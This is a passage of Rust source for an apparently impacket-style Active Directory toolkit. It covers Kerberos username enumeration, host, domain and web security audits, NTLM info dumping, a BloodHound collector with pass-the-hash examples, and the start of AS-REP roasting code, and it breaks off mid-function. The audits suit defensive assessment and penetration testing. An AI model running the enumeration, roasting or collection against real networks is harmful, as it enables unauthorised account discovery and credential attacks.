                                KrbErrorCode::KDC_ERR_PREAUTH_FAILED => {
                                    valid.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                                }
                                KrbErrorCode::KDC_ERR_CLIENT_REVOKED => {
                                    println!("[!] [LOCKED/DISABLED] {}@{} (Account disabled/locked out)", user, d);
                                    valid.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                                }
                                _ => {}
                            }
                        }
                        Err(_) => {}
                    }
                } else {
                    let req = Krb5AsReq::new(&d, user, AdCompatProfile::UniversalAuto);
                    match send_as_req_live(&kdc, 88, &req, timeout) {
                        Ok(KdcAsResponse::Error { error_code, .. }) => {
                            match error_code {
                                KrbErrorCode::KDC_ERR_PREAUTH_REQUIRED => {
                                    println!("[+] [VALID USER] {}@{}", user, d);
                                    valid.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                                }
                                KrbErrorCode::KDC_ERR_CLIENT_REVOKED => {
                                    println!("[!] [LOCKED/DISABLED] {}@{} (Account disabled or locked)", user, d);
                                    valid.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                                }
                                _ => {}
                            }
                        }
                        Ok(KdcAsResponse::AsRep { .. }) => {
                            println!("[+] [VALID USER / NO-PREAUTH ROASTABLE!] {}@{}", user, d);
                            valid.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                            success.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                        }
                        Err(_) => {}
                    }
                }
            });
        }
    });

    let elapsed = start_time.elapsed();
    let total_valid = valid_count.load(std::sync::atomic::Ordering::Relaxed);
    let total_success = success_count.load(std::sync::atomic::Ordering::Relaxed);

    println!(
        "\n[*] Kerbrute complete in {:.2}s: Tested {} users | Valid: {} | Success: {}",
        elapsed.as_secs_f32(),
        total_users,
        total_valid,
        total_success
    );
}

fn cmd_audit(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs audit <SCOPE> <TARGET> [options]");
        println!("       impacket-rs audit host domain/user:password@192.168.1.10");
        println!("       impacket-rs audit domain domain/user:password@192.168.1.10 -base-dn DC=corp,DC=local");
        println!();
        println!("Scopes:");
        println!("  host    Agentless remote host security audit via SMB / MSRPC (WinReg + SCMR).");
        println!("          Checks LSA Protection (RunAsPPL), Credential Guard (LsaCfgFlags),");
        println!("          WDigest plaintext caching, UAC (EnableLUA, LocalAccountTokenFilterPolicy),");
        println!("          AlwaysInstallElevated, SMB Signing requirement, and unquoted service paths.");
        println!("  domain  Agentless Active Directory domain security audit via LDAP.");
        println!("          Checks Kerberoastable accounts, AS-REP Roastable accounts (no preauth),");
        println!("          privileged accounts (adminCount=1), weak account flags, delegations,");
        println!("          and ADSecurity.org posture (dsHeuristics, Pre-Win2K, pwdLastSet, Kerberos).");
        println!("  web     Non-destructive IIS / ASP.NET / Exchange HTTP & TLS ALPN posture audit.");
        println!("          Checks CVE-2026-105519, CVE-2026-142748 (NemesIIS), CVE-2026-145705 (IIS2Bleed),");
        println!("          and CVE-2026-145693 (Exchange OWA).");
        println!();
        println!("Options:");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        println!("  -base-dn <DN>      Custom LDAP search base DN (defaults to RootDSE defaultNamingContext)");
        println!("  -dc-ip <IP>        Domain controller IP address");
        println!("  -port <PORT>       Target port (445 for host, 389/636 for domain)");
        println!("  -p <PORTS>         Comma-separated web ports (default: 80,443)");
        println!("  --format <FMT>     Output format: text | json | yaml");
        if args.iter().any(|a| a == "-h" || a == "--help") {
            return;
        }
        std::process::exit(1);
    }

    let scope = args[0].to_ascii_lowercase();
    match scope.as_str() {
        "host" => cmd_audit_host(&args[1..]),
        "domain" => cmd_audit_domain(&args[1..]),
        "web" => cmd_audit_web(&args[1..]),
        _ => {
            if args[0].contains('@') || args[0].contains('/') || args[0].contains('\\') || args[0].contains('.') {
                cmd_audit_host(args);
            } else {
                eprintln!("[-] Unknown audit scope '{}'. Use 'host', 'domain', or 'web'.", args[0]);
                std::process::exit(1);
            }
        }
    }
}

fn cmd_audit_host(args: &[String]) {
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    println!("[*] Starting remote host security audit against {}...", spec.effective_target_ip());

    let mut total_vulns = 0;

    // 1. Audit Remote Registry
    println!("\n[*] Phase 1: Auditing Remote Registry (MS-RRP on \\pipe\\winreg)...");
    match open_pipe_transport(&spec, "winreg", IFACE_RRP) {
        Ok(transport) => {
            let mut rrp_client = RrpClient::new(transport);
            match rrp_client.audit_security_settings() {
                Ok(report) => {
                    println!("    [+] Successfully queried remote host security policies:");
                    for check in report.all_checks() {
                        let marker = if check.vulnerable {
                            total_vulns += 1;
                            "[!]"
                        } else {
                            "[+]"
                        };
                        println!("    {} {:<32} : {}", marker, check.value_name, check.status);
                        if check.vulnerable {
                            println!("       -> Remediation: {}", check.remediation);
                        }
                    }
                    if let Some(refl) = impacket_smb::audit_ntlm_reflection_posture(
                        spec.effective_target_ip(),
                        !report.smb_signing_required.vulnerable,
                        "SMB2/3",
                    ) {
                        total_vulns += 1;
                        println!("    [!] {:<32} : {}", refl.cve, refl.issue);
                        println!("       -> Remediation: {}", refl.remediation);
                    }
                }
                Err(e) => {
                    eprintln!("    [-] Failed to query registry security keys: {}", e);
                }
            }
        }
        Err(e) => {
            println!("    [-] Unable to connect to \\pipe\\winreg (Remote Registry may be disabled): {}", e);
        }
    }

    // 2. Audit Windows Services via SCMR
    println!("\n[*] Phase 2: Auditing Windows Services (MS-SCMR on \\pipe\\svcctl)...");
    match open_pipe_transport(&spec, "svcctl", IFACE_SCMR) {
        Ok(transport) => {
            let mut scm_client = ScmrClient::new(transport);
            match scm_client.audit_services() {
                Ok(findings) => {
                    println!("    [+] Analyzed {} total Windows services.", findings.len());
                    let unquoted: Vec<_> = findings.iter().filter(|f| f.is_unquoted).collect();
                    if unquoted.is_empty() {
                        println!("    [+] No unquoted service paths detected.");
                    } else {
                        println!("    [!] Detected {} UNQUOTED service path(s) (Privilege Escalation Risk):", unquoted.len());
                        for s in &unquoted {
                            total_vulns += 1;
                            println!("       - Service: {} ({})", s.service_name, s.display_name);
                            println!("         Binary:  {}", s.binary_path);
                            println!("         Account: {}", s.service_account);
                        }
                    }

                    let third_party_sys: Vec<_> = findings.iter().filter(|f| f.is_third_party_system).collect();
                    if !third_party_sys.is_empty() {
                        println!("    [*] Found {} third-party service(s) running as LocalSystem/SYSTEM.", third_party_sys.len());
                    }
                }
                Err(e) => {
                    eprintln!("    [-] Failed to audit services over SCMR: {}", e);
                }
            }
        }
        Err(e) => {
            println!("    [-] Unable to connect to \\pipe\\svcctl: {}", e);
        }
    }

    println!("\n========================================================================");
    if total_vulns > 0 {
        println!("[!] Audit Complete: Identified {} actionable security finding(s)!", total_vulns);
    } else {
        println!("[+] Audit Complete: No critical host misconfigurations identified.");
    }
    println!("========================================================================");
}

fn cmd_audit_domain(args: &[String]) {
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut dc_ip = spec.effective_target_ip().to_string();
    let mut port = 389u16;
    let mut custom_base_dn: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-dc-ip" => {
                if i + 1 < args.len() {
                    dc_ip = args[i + 1].clone();
                    i += 1;
                }
            }
            "-port" => {
                if i + 1 < args.len() {
                    if let Ok(p) = args[i + 1].parse() {
                        port = p;
                    }
                    i += 1;
                }
            }
            "-base-dn" | "-base" if i + 1 < args.len() => {
                custom_base_dn = Some(args[i + 1].clone());
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }

    let addr = format!("{}:{}", dc_ip, port);
    println!("[*] Connecting to Active Directory LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Performing LDAP bind as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
    } else {
        println!("[*] Performing anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous LDAP bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = if let Some(b) = custom_base_dn {
        b
    } else if !spec.domain.is_empty() {
        spec.domain
            .split('.')
            .map(|part| format!("DC={}", part))
            .collect::<Vec<_>>()
            .join(",")
    } else {
        match client.search("", SearchScope::BaseObject, &filter_present("objectClass"), &["defaultNamingContext"]) {
            Ok(entries) => {
                entries
                    .first()
                    .and_then(|e| e.get_string("defaultNamingContext"))
                    .unwrap_or_else(|| "DC=domain,DC=local".into())
            }
            Err(_) => "DC=domain,DC=local".into(),
        }
    };

    println!("[*] Auditing domain security across base DN: '{}'...", base_dn);

    let report = match impacket_ldap::audit_domain_security(&mut client, &base_dn) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("[-] Domain audit failed: {}", e);
            std::process::exit(1);
        }
    };

    println!("\n========================================================================");
    println!("[+] Active Directory Domain Security Posture Report");
    println!("========================================================================");
    println!("Base DN: {}", report.base_dn);
    println!("Total Security Principals Audited: {}", report.total_users_audited);

    // 1. Kerberoasting
    println!("\n[*] 1. Kerberoastable User Accounts (Offline TGS Cracking Risk):");
    println!("------------------------------------------------------------------------");
    if report.kerberoastable_accounts.is_empty() {
        println!("    [+] No Kerberoastable user accounts detected.");
    } else {
        for a in &report.kerberoastable_accounts {
            let admin_tag = if a.is_admin { " [ADMIN / HIGH-VALUE]" } else { "" };
            println!("    [!] {}{} (SPNs: {})", a.sam_account_name, admin_tag, a.spns.join(", "));
            println!("        DN: {}", a.dn);
        }
    }

    // 2. AS-REP Roasting
    println!("\n[*] 2. AS-REP Roastable Accounts (Kerberos Pre-Authentication Disabled):");
    println!("------------------------------------------------------------------------");
    if report.asrep_roastable_accounts.is_empty() {
        println!("    [+] No AS-REP roastable accounts found.");
    } else {
        for a in &report.asrep_roastable_accounts {
            let admin_tag = if a.is_admin { " [ADMIN / HIGH-VALUE]" } else { "" };
            println!("    [!] {}{} (UAC: 0x{:08X})", a.sam_account_name, admin_tag, a.user_account_control);
            println!("        DN: {}", a.dn);
        }
    }

    // 3. AdminCount Accounts
    println!("\n[*] 3. Protected Accounts (adminCount = 1 / AdminSDHolder Target):");
    println!("------------------------------------------------------------------------");
    if report.admin_count_accounts.is_empty() {
        println!("    [+] No adminCount=1 accounts found.");
    } else {
        for a in &report.admin_count_accounts {
            println!("    [*] {} (DN: {})", a.sam_account_name, a.dn);
        }
    }

    // 4. Weak Policies
    println!("\n[*] 4. Weak Account Password Policies:");
    println!("------------------------------------------------------------------------");
    if report.weak_policy_accounts.is_empty() {
        println!("    [+] No accounts with reversible encryption or missing password requirement.");
    } else {
        for a in &report.weak_policy_accounts {
            println!("    [!] {} -> Flags: [{}]", a.sam_account_name, a.flags.join(", "));
        }
    }

    // 5. Kerberos Delegations
    println!("\n[*] 5. Kerberos Delegation Configurations:");
    println!("------------------------------------------------------------------------");
    if report.delegations.is_empty() {
        println!("    [+] No delegation configurations found.");
    } else {
        for d in &report.delegations {
            match &d.delegation {
                impacket_ldap::DelegationType::Unconstrained { is_dc } => {
                    let dc_tag = if *is_dc { " (Domain Controller)" } else { " [!] UNCONSTRAINED RISK" };
                    println!("    - {} : Unconstrained Delegation{}", d.sam_account_name, dc_tag);
                }
                impacket_ldap::DelegationType::Constrained { protocol_transition, allowed_targets } => {
                    let trans_tag = if *protocol_transition { " [Protocol Transition / S4U2Self]" } else { "" };
                    println!("    - {} : Constrained Delegation{} -> Targets: [{}]", d.sam_account_name, trans_tag, allowed_targets.join(", "));
                }
                impacket_ldap::DelegationType::ResourceBased { allowed_sids } => {
                    println!("    - {} : RBCD configured (Allowed SIDs: {})", d.sam_account_name, allowed_sids.len());
                }
            }
        }
    }

    println!("\n========================================================================");
    println!("[*] Domain Audit Summary: {} total high-risk misconfiguration(s) discovered.", report.high_risk_finding_count());
    println!("========================================================================");

    // 6. ADSecurity.org & 2025-2026 AD/Kerberos Posture Checks
    let format = parse_audit_format(args);
    let ad_sec_findings = collect_ad_sec_findings(&mut client, &base_dn, &report);
    let krb_findings = impacket_krb5::audit_kdc_relay_posture(false, false);
    print_ad_sec_and_krb_findings(&ad_sec_findings, &krb_findings, format);
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum AuditOutputFormat {
    Text,
    Json,
    Yaml,
}

fn parse_audit_format(args: &[String]) -> AuditOutputFormat {
    let mut i = 0;
    while i < args.len() {
        if (args[i] == "--format" || args[i] == "-format") && i + 1 < args.len() {
            return match args[i + 1].to_ascii_lowercase().as_str() {
                "json" => AuditOutputFormat::Json,
                "yaml" | "yml" => AuditOutputFormat::Yaml,
                _ => AuditOutputFormat::Text,
            };
        }
        i += 1;
    }
    AuditOutputFormat::Text
}

fn json_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c => out.push(c),
        }
    }
    out
}

fn collect_ad_sec_findings<S: std::io::Read + std::io::Write>(
    client: &mut impacket_ldap::LdapClient<S>,
    base_dn: &str,
    report: &impacket_ldap::DomainSecurityReport,
) -> Vec<impacket_ldap::AdSecFinding> {
    use impacket_ldap::{
        audit_ds_heuristics, audit_fake_password_change, audit_pre_win2k_group,
        filter_equality, filter_present, parse_repl_metadata_unix_time, SearchScope,
    };

    let mut findings = Vec::new();

    // 1. dsHeuristics in configurationNamingContext
    if let Ok(root) = client.search("", SearchScope::BaseObject, &filter_present("objectClass"), &["configurationNamingContext"]) {
        if let Some(cfg_nc) = root.first().and_then(|e| e.get_string("configurationNamingContext")) {
            let ds_dn = format!("CN=Directory Service,CN=Windows NT,CN=Services,{}", cfg_nc);
            if let Ok(entries) = client.search(&ds_dn, SearchScope::BaseObject, &filter_present("objectClass"), &["dsHeuristics"]) {
                if let Some(val) = entries.first().and_then(|e| e.get_string("dsHeuristics")) {
                    findings.extend(audit_ds_heuristics(&val));
                }
            }
        }
    }

    // 2. Pre-Windows 2000 Compatible Access
    let pre_win2k_dn = format!("CN=Pre-Windows 2000 Compatible Access,CN=Builtin,{}", base_dn);
    if let Ok(entries) = client.search(&pre_win2k_dn, SearchScope::BaseObject, &filter_present("objectClass"), &["member"]) {
        if let Some(entry) = entries.first() {
            let members: Vec<String> = entry.get_all_strings("member");
            let member_refs: Vec<&str> = members.iter().map(String::as_str).collect();
            findings.extend(audit_pre_win2k_group(&member_refs));
        }
    }

    // 3. Fake password change detection scoped to adminCount=1 accounts
    for admin in &report.admin_count_accounts {
        let filter = filter_equality("sAMAccountName", &admin.sam_account_name);
        if let Ok(entries) = client.search(base_dn, SearchScope::WholeSubtree, &filter, &["pwdLastSet", "msDS-ReplAttributeMetaData"]) {
            if let Some(entry) = entries.first() {
                if let (Some(pls_str), Some(meta_xml)) = (
                    entry.get_string("pwdLastSet"),
                    entry.get_string("msDS-ReplAttributeMetaData"),
                ) {
                    if let (Ok(pls_filetime), Some(repl_unix)) = (
                        pls_str.parse::<u64>(),
                        parse_repl_metadata_unix_time(&meta_xml, "unicodePwd"),
                    ) {
                        if pls_filetime > 116_444_736_000_000_000 {
                            let pls_unix = ((pls_filetime - 116_444_736_000_000_000) / 10_000_000) as i64;
                            if let Some(f) = audit_fake_password_change(&admin.sam_account_name, pls_unix, repl_unix) {
                                findings.push(f);
                            }
                        }
                    }
                }
            }
        }
    }

    findings
}

fn print_ad_sec_and_krb_findings(
    ad_sec: &[impacket_ldap::AdSecFinding],
    krb: &[impacket_krb5::KrbPostureFinding],
    format: AuditOutputFormat,
) {
    match format {
        AuditOutputFormat::Json => {
            println!("{{");
            println!("  \"ad_sec_findings\": [");
            for (idx, f) in ad_sec.iter().enumerate() {
                let comma = if idx + 1 < ad_sec.len() { "," } else { "" };
                println!(
                    "    {{\"category\":\"{}\",\"severity\":\"{}\",\"target\":\"{}\",\"issue\":\"{}\"}}{}",
                    json_escape(f.category),
                    f.severity.as_str(),
                    json_escape(&f.target),
                    json_escape(&f.issue),
                    comma
                );
            }
            println!("  ],");
            println!("  \"kerberos_posture\": [");
            for (idx, k) in krb.iter().enumerate() {
                let comma = if idx + 1 < krb.len() { "," } else { "" };
                println!(
                    "    {{\"cve\":\"{}\",\"issue\":\"{}\"}}{}",
                    json_escape(k.cve),
                    json_escape(&k.issue),
                    comma
                );
            }
            println!("  ]");
            println!("}}");
        }
        AuditOutputFormat::Yaml => {
            println!("ad_sec_findings:");
            for f in ad_sec {
                println!("  - category: \"{}\"", json_escape(f.category));
                println!("    severity: \"{}\"", f.severity.as_str());
                println!("    target: \"{}\"", json_escape(&f.target));
                println!("    issue: \"{}\"", json_escape(&f.issue));
            }
            println!("kerberos_posture:");
            for k in krb {
                println!("  - cve: \"{}\"", json_escape(k.cve));
                println!("    issue: \"{}\"", json_escape(&k.issue));
            }
        }
        AuditOutputFormat::Text => {
            println!("\n[*] 6. ADSecurity.org & 2025-2026 Posture Checks:");
            println!("------------------------------------------------------------------------");
            if ad_sec.is_empty() {
                println!("    [+] No dsHeuristics, Pre-Win2K, or pwdLastSet metadata anomalies found.");
            } else {
                for f in ad_sec {
                    println!("    [!] [{}] {} ({}): {}", f.severity.as_str(), f.category, f.target, f.issue);
                }
            }
            for k in krb {
                println!("    [*] [{}] {}", k.cve, k.issue);
            }
        }
    }
}

fn cmd_audit_web(args: &[String]) {
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs audit web <host> [-p 80,443] [--tls] [--timeout <ms>] [--format text|json|yaml]");
        if args.iter().any(|a| a == "-h" || a == "--help") {
            return;
        }
        std::process::exit(1);
    }

    let host = args[0].trim();
    let format = parse_audit_format(args);
    let mut ports: Vec<u16> = vec![80, 443];
    let mut force_tls = false;
    let mut timeout_ms = 3000u64;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-p" | "--ports" if i + 1 < args.len() => {
                ports = args[i + 1]
                    .split(',')
                    .filter_map(|p| p.trim().parse::<u16>().ok())
                    .collect();
                i += 2;
            }
            "--tls" => {
                force_tls = true;
                i += 1;
            }
            "--timeout" if i + 1 < args.len() => {
                timeout_ms = args[i + 1].parse().unwrap_or(3000);
                i += 2;
            }
            _ => i += 1,
        }
    }

    let mut results = Vec::new();
    for port in ports {
        let use_tls = force_tls || port == 443 || port == 8443;
        match impacket_experimental::http_audit::probe_web_target(host, port, use_tls, timeout_ms) {
            Ok(res) => results.push(res),
            Err(e) => {
                if format == AuditOutputFormat::Text {
                    eprintln!("    [-] {}:{} -> {}", host, port, e);
                }
            }
        }
    }

    match format {
        AuditOutputFormat::Json => {
            println!("[");
            for (r_idx, r) in results.iter().enumerate() {
                let r_comma = if r_idx + 1 < results.len() { "," } else { "" };
                println!("  {{");
                println!("    \"target\": \"{}\",", json_escape(&r.target));
                println!("    \"port\": {},", r.port);
                println!("    \"tls\": {},", r.tls);
                println!("    \"alpn\": {},", r.alpn.as_ref().map(|a| format!("\"{}\"", json_escape(a))).unwrap_or_else(|| "null".into()));
                println!("    \"findings\": [");
                for (f_idx, f) in r.findings.iter().enumerate() {
                    let f_comma = if f_idx + 1 < r.findings.len() { "," } else { "" };
                    println!(
                        "      {{\"cve\":\"{}\",\"component\":\"{}\",\"severity\":\"{}\",\"evidence\":\"{}\"}}{}",
                        json_escape(f.cve),
                        json_escape(f.component),
                        json_escape(f.severity),
                        json_escape(&f.evidence),
                        f_comma
                    );
                }
                println!("    ]");
                println!("  }}{}", r_comma);
            }
            println!("]");
        }
        AuditOutputFormat::Yaml => {
            println!("results:");
            for r in &results {
                println!("  - target: \"{}\"", json_escape(&r.target));
                println!("    port: {}", r.port);
                println!("    tls: {}", r.tls);
                if let Some(ref alpn) = r.alpn {
                    println!("    alpn: \"{}\"", json_escape(alpn));
                }
                println!("    findings:");
                for f in &r.findings {
                    println!("      - cve: \"{}\"", json_escape(f.cve));
                    println!("        component: \"{}\"", json_escape(f.component));
                    println!("        severity: \"{}\"", json_escape(f.severity));
                    println!("        evidence: \"{}\"", json_escape(&f.evidence));
                }
            }
        }
        AuditOutputFormat::Text => {
            println!("[*] Auditing IIS / ASP.NET / Exchange web posture on {}...", host);
            for r in &results {
                println!("    [*] {}:{} (tls={}, alpn={:?}, status={:?})", r.target, r.port, r.tls, r.alpn, r.status_line);
                if r.findings.is_empty() {
                    println!("        [+] No IIS/Exchange 2026 CVE indicators observed.");
                } else {
                    for f in &r.findings {
                        println!("        [!] [{}] {} ({}) - {}", f.severity, f.cve, f.component, f.evidence);
                        println!("            -> Remediation: {}", f.remediation);
                    }
                }
            }
        }
    }
}

fn cmd_dump_ntlm_info(args: &[String]) {
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let mut port = 445u16;
    let mut as_json = false;
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-port" if i + 1 < args.len() => {
                port = args[i + 1].parse().unwrap_or(445);
                i += 2;
            }
            "-json" | "--json" => {
                as_json = true;
                i += 1;
            }
            _ => i += 1,
        }
    }
    match dump_ntlm_info_live(spec.effective_target_ip(), port, spec.compat_profile, DEFAULT_TIMEOUT) {
        Ok(report) => {
            if as_json {
                print_ntlm_report_json(&report);
            } else {
                print_ntlm_report(&report);
            }
        }
        Err(e) => {
            eprintln!("[-] DumpNTLMInfo error: {}", e);
            std::process::exit(1);
        }
    }
}

struct BloodHoundCliOptions {
    output_path: Option<String>,
    as_json: bool,
    custom_base: Option<String>,
    port: u16,
}

fn parse_bloodhound_cli_options(args: &[String]) -> BloodHoundCliOptions {
    let mut opts = BloodHoundCliOptions {
        output_path: None,
        as_json: false,
        custom_base: None,
        port: 389,
    };
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-o" | "-output" if i + 1 < args.len() => {
                opts.output_path = Some(args[i + 1].clone());
                i += 1;
            }
            "-zip" | "--zip" => opts.as_json = false,
            "-json" | "--json" => opts.as_json = true,
            "-base" if i + 1 < args.len() => {
                opts.custom_base = Some(args[i + 1].clone());
                i += 1;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse::<u16>() {
                    opts.port = p;
                }
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }
    opts
}

fn export_bloodhound_results(dump: &impacket_ldap::BloodHoundDump, opts: &BloodHoundCliOptions) {
    let timestamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);

    if opts.as_json {
        let dir_str = opts.output_path.clone().unwrap_or_else(|| format!("{}_bloodhound", timestamp));
        let dir_path = std::path::Path::new(&dir_str);
        if let Err(e) = dump.write_to_directory(dir_path) {
            eprintln!("[-] Failed writing BloodHound JSON files: {}", e);
            std::process::exit(1);
        }
        println!("[+] Successfully exported BloodHound v5 JSON files to '{}'.", dir_str);
    } else {
        let file_str = opts.output_path.clone().unwrap_or_else(|| format!("{}_BloodHound.zip", timestamp));
        let file_path = std::path::Path::new(&file_str);
        if let Err(e) = dump.write_to_zip_file(file_path) {
            eprintln!("[-] Failed writing BloodHound ZIP bundle: {}", e);
            std::process::exit(1);
        }
        println!("[+] Successfully generated BloodHound CE v5 ZIP bundle at '{}'.", file_str);
        println!("[*] Upload this ZIP archive directly into BloodHound Community Edition v5 to ingest.");
    }
}

fn cmd_bloodhound(args: &[String]) {
    use impacket_ldap::collect_bloodhound_data;
    use impacket_ldap::LdapClient;

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs bloodhound <TARGET> [options]");
        println!();
        println!("BloodHound Community Edition (v5+) Active Directory Collector & Ingestor Suite:");
        println!("  Collects domain users, computers, groups, and domains into BloodHound v5 format");
        println!();
        println!("Options:");
        println!("  -o, -output <PATH>    Output ZIP archive or directory (default: <TIMESTAMP>_BloodHound.zip)");
        println!("  -zip                  Export as a bundled BloodHound v5 .zip archive (default)");
        println!("  -json                 Export as individual BloodHound v5 .json files in directory");
        println!("  -base <BASE_DN>       Active Directory Base DN override");
        println!("  -port <PORT>          LDAP port (default: 389)");
        println!("  -hashes LM:NT         NTLM pass-the-hash authentication");
        println!("  -dc-ip <IP>           Domain Controller IP address override");
        println!();
        println!("Examples:");
        println!("  impacket-rs bloodhound corp.local/admin:Password123@dc01");
        println!("  impacket-rs bloodhound corp.local/admin:Password123@dc01 -o bloodhound_corp.zip");
        println!("  impacket-rs bloodhound corp.local/admin@dc01 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 -json -o ./bh_output/");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let opts = parse_bloodhound_cli_options(args);
    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, opts.port);
    println!("[*] Connecting to Active Directory LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    } else {
        println!("[*] Proceeding with anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let domain = if !spec.domain.is_empty() {
        spec.domain.clone()
    } else {
        "DOMAIN.LOCAL".to_string()
    };

    println!("[*] Collecting Active Directory graph data for domain '{}'...", domain.to_uppercase());
    let dump = match collect_bloodhound_data(&mut client, &domain, opts.custom_base.as_deref()) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] BloodHound collection failed: {}", e);
            std::process::exit(1);
        }
    };

    println!("[+] Extraction complete:");
    println!("    Users     : {}", dump.users.len());
    println!("    Computers : {}", dump.computers.len());
    println!("    Groups    : {}", dump.groups.len());
    println!("    Domains   : {}", dump.domains.len());

    export_bloodhound_results(&dump, &opts);
    client.unbind().ok();
}

fn cmd_get_np_users(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: GetNPUsers <DOMAIN/USER[:PASSWORD]@KDC_IP> [options]");
        println!("Options:");
        println!("  -fast <FILE>         FAST armor ticket file (.ccache or .kirbi, RFC 6113)");
        println!("  -kdc-proxy <HOST[:PORT]> Tunnel AS-REQ via MS-KKDCP over HTTPS (port 443)");
        println!("  -dc-ip <IP>          Domain Controller IP (overrides target)");
        return;
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut fast_file: Option<String> = None;
    let mut kdc_proxy: Option<String> = None;
    let mut dc_ip: Option<String> = None;
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-fast" if i + 1 < args.len() => {
                fast_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-kdc-proxy" | "-kkdcp" if i + 1 < args.len() => {
                kdc_proxy = Some(args[i + 1].clone());
                i += 2;
            }
            "-dc-ip" if i + 1 < args.len() => {
                dc_ip = Some(args[i + 1].clone());
                i += 2;
            }
            _ => {
                i += 1;
            }
        }
    }
    let kdc_host = dc_ip.as_deref().unwrap_or_else(|| spec.effective_target_ip());

    if let Some(ffile) = &fast_file {
        let fbytes = match std::fs::read(ffile) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Failed reading FAST armor file '{}': {}", ffile, e);
                std::process::exit(1);
            }
        };
        let armor_config = match CCache::parse(&fbytes) {
            Ok(cc) => FastArmorConfig::from_ccache(&cc),
            Err(_) => FastArmorConfig::from_kirbi_bytes(&fbytes),
        };
        let armor_config = match armor_config {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed loading FAST armor credential: {}", e);
                std::process::exit(1);
            }
        };
        let req = Krb5AsReq::new(&spec.domain, &spec.username, spec.compat_profile);
        println!(
            "[*] Armoring GetNPUsers request with FAST (armor principal: {}@{}, etype: {})",
            armor_config.armor_client_name, armor_config.armor_realm, armor_config.armor_etype
        );
        match send_fast_armored_as_req_live(kdc_host, 88, &armor_config, &req, None, DEFAULT_TIMEOUT) {
            Ok((KdcAsResponse::Error { error_code, .. }, _)) => {
                println!(
                    "[-] User '{}@{}': {} (code={})",
